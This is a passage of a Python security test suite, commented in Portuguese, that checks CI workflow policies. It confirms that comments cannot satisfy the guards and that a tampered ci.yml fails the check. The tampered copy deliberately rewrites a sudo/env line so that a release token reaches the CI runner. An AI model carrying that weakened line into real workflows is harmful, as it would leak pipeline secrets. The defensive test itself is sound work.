            shutil.copy(os.path.join(ROOT, "src", "components", "ui", "time-ago.tsx"), os.path.join(d, "src", "components", "ui", "time-ago.tsx"))
            c = os.path.join(d, ".github", "workflows", arq)
            t = open(c, encoding="utf-8").read()
            t2 = fn(t)
            open(c, "w", encoding="utf-8").write(t2)
            r = subprocess.run([sys.executable, os.path.join(d, "tests", "seguranca", "workflow_policy_test.py")], capture_output=True, text=True,
                               env={**os.environ, "NEXO_RAIZ_POLITICA": d, "NEXO_SEM_AUTOTESTE_POLITICA": "1"}, timeout=300)
            check(f"de ponta a ponta (29ª): {nome} → a suíte inteira reprova na verificação {marca}",
                  t2 != t and r.returncode != 0 and f"✗ {marca}" in r.stdout, r.stdout[-300:])
        finally:
            shutil.rmtree(d, ignore_errors=True)


def autoteste_sem_comentarios():
    """N9: um comentário com o texto esperado não satisfaz nenhuma verificação (funções e uma cópia adulterada do ci.yml)."""
    print("# Guardiões ignoram comentários (auditoria 8, N9)")
    check("codigo_shell: comentário de linha inteira some", "sudo -E env -u LIBERACAO_TOKEN" not in codigo_shell("# sudo -E env -u LIBERACAO_TOKEN\nsudo python3 x"))
    check("codigo_shell: comentário no fim da linha some", "env -u LIBERACAO_TOKEN" not in codigo_shell("sudo -E python3 x  # env -u LIBERACAO_TOKEN"))
    check("codigo_shell: # dentro de aspas e no meio de palavra continua", codigo_shell('echo "a # b" c#d') == 'echo "a # b" c#d')
    check("codigo_shell: continuação de linha juntada", codigo_shell("sudo -E env -u X \\\n  python3 y") == "sudo -E env -u X   python3 y")
    check("codigo_py: comentário e docstring somem, strings do código ficam",
          "COMANDO.fullmatch(" not in codigo_py('"""COMANDO.fullmatch("""\n# COMANDO.fullmatch(\nx = 1\n') and '"a"' in codigo_py('x = "a"\n'))
    import shutil
    import tempfile
    d = tempfile.mkdtemp(prefix="politica-wf-")
    try:
        shutil.copytree(os.path.join(ROOT, ".github"), os.path.join(d, ".github"))
        os.makedirs(os.path.join(d, "tests", "seguranca"))
        for f in ("workflow_policy_test.py",):
            shutil.copy(os.path.abspath(__file__), os.path.join(d, "tests", "seguranca", f))
        ci = os.path.join(d, ".github", "workflows", "ci.yml")
        t = open(ci, encoding="utf-8").read()
        alvo = "/usr/bin/sudo -n /usr/bin/env -i PATH=/usr/sbin:/usr/bin:/sbin:/bin HOME=/root"
        adulterado = t.replace(alvo, "# /usr/bin/sudo -n /usr/bin/env -i PATH=/usr/sbin:/usr/bin:/sbin:/bin\n          /usr/bin/sudo -n /usr/bin/env HOME=/root", 1)
        check("cópia adulterada: o token passou a chegar ao executor, com o texto antigo só num comentário", adulterado != t)
        open(ci, "w", encoding="utf-8").write(adulterado)
        r = subprocess.run([sys.executable, os.path.join(d, "tests", "seguranca", "workflow_policy_test.py")], capture_output=True, text=True,
                           env={**os.environ, "NEXO_RAIZ_POLITICA": d, "NEXO_SEM_AUTOTESTE_POLITICA": "1"}, timeout=300)
        check("cópia adulterada: a verificação do token REPROVA (o comentário não conta)",
              r.returncode != 0 and "✗ ci: o token de leitura não chega ao executor" in r.stdout, r.stdout[-300:])
    finally:
        shutil.rmtree(d, ignore_errors=True)


def test_politica_dos_workflows():
    assert run_all() == 0


if __name__ == "__main__":
    if sys.argv[1:] == ["--manifesto"]:
        # gera o manifesto dos workflows atuais (para revisar e gravar em tests/seguranca/workflows-aprovados.json)
        print(json.dumps(manifesto_de({f: load(f) for f in sorted(os.listdir(WF)) if f.endswith((".yml", ".yaml"))}), ensure_ascii=False, indent=1))
        sys.exit(0)
    sys.exit(1 if run_all() else 0)
